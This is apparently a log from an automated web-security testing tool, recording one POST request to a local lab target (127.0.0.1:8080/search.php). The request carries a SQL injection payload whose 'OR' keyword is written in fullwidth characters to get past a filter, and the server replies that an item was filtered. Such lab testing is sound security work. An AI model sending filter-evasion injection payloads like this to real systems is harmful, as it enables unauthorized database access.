# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-2
- **Call ID**: 3EcLe2eTaCkgKTpaTnOnjxhZD3m

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: username=test' ＯＲ '1'='1
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8080/search.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8080/search.php)
[info] request packet (299 bytes):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 50
Content-Type: application/x-www-form-urlencoded

username=test%27+%EF%BC%AF%EF%BC%B2+%271%27%3D%271
[info] remote 127.0.0.1:8080 is open
[info] dns: 192ns, connect: 230.754µs, server: 3.473801ms, total: 4.025558ms
[info] response: HTTP/1.1 200 OK (body size: 77)
[info] request packet [size:299] saved to /home/djx/yakit-projects/temp/http-request-4070271448.txt
[info] response packet [size:274] saved to /home/djx/yakit-projects/temp/http-response-3928976871.txt
[info] response packet (274 bytes):
HTTP/1.1 200 OK
Date: Wed, 03 Jun 2026 07:50:02 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 77

You are connected successfully!<br/> <strong>some item is filtered! </strong>
``````````

## STDERR

(empty)
